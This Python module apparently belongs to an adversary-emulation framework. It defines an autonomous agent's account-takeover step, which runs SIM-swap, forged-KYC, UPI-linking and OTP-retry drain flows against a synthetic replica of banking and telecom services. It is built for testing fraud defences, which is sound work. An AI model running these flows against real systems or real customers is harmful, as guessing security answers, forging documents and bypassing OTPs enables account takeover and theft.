"""Account-takeover module (real): exploit the replica flow for the archetype.

Maps to ATT&CK T1531 (Account Access Removal) — or T1451 (SIM swap) for the sim
archetype. It only ever calls the scope-guarded replica, using the synthetic
credentials recon + social-engineering placed on the blackboard. It demonstrates
*adaptation*: if the first attempt is rejected it retries, which trips the
replica's retry-bypass weakness.
"""

from __future__ import annotations

from afa.agent.module import ActionResult, Module, Observation, Plan, RunContext
from afa.attack import ACCOUNT_TAKEOVER, SIM_SWAP


def _result(res: dict) -> ActionResult:
    return ActionResult(ok=res["ok"], stage=res["stage"], detail=res["detail"], data=res["data"])


# archetype -> primary replica flow
_FLOW = {
    "arrest": "upi_drain",
    "sim": "sim_swap",
    "kyc": "kyc_update",
    "upi": "upi_link",
    "courier": "kyc_update",
    "loan": "upi_link",
}


class AccountTakeoverModule(Module):
    name = "account_takeover"
    live = False  # only touches the synthetic replica

    @property
    def attack(self):  # type: ignore[override]
        return self._attack

    def __init__(self) -> None:
        self._attack = ACCOUNT_TAKEOVER

    def plan(self, ctx: RunContext) -> Plan:
        flow = _FLOW.get(ctx.archetype, "kyc_update")
        self._attack = SIM_SWAP if flow == "sim_swap" else ACCOUNT_TAKEOVER
        return Plan(
            intent=f"Exploit replica flow '{flow}' using disclosed synthetic credentials.",
            attack=self._attack,
            live=False,
        )

    async def act(self, ctx: RunContext, plan: Plan) -> ActionResult:
        flow = _FLOW.get(ctx.archetype, "kyc_update")
        cid = ctx.blackboard.get("customer_id", ctx.profile.customer_id)
        vpa = {"customer_id": cid, "caller_id_matches": False, "new_vpa": "attacker@replica"}

        if flow == "sim_swap":
            # A deliberately wrong answer exercises the weak identity check.
            payload = {"customer_id": cid, "security_answer": "guess"}
            return _result(await ctx.client.post("/sim/swap", payload))

        if flow == "kyc_update":
            unverified = {"customer_id": cid, "update_link_verified": False}
            await ctx.client.post("/kyc/update", unverified)
            doc = {**unverified, "submitted_document": "forged.pdf"}
            return _result(await ctx.client.post("/kyc/update", doc))

        if flow == "upi_link":
            return _result(await ctx.client.post("/upi/link", vpa))

        # upi_drain: link a VPA, then push a recharge, retrying to trip the OTP bypass.
        await ctx.client.post("/upi/link", vpa)
        res = await ctx.client.post("/recharge", {"customer_id": cid, "otp": "000000"})
        if not res["ok"]:
            res = await ctx.client.post("/recharge", {"customer_id": cid, "otp": "000000"})  # adapt
        return _result(res)

    def observe(self, ctx: RunContext, result: ActionResult) -> Observation:
        return Observation(
            success=result.ok,
            note=("takeover achieved" if result.ok else "takeover blocked by defence"),
            blackboard_update={
                "takeover_complete": result.ok,
                "takeover_stage": result.stage,
            },
        )
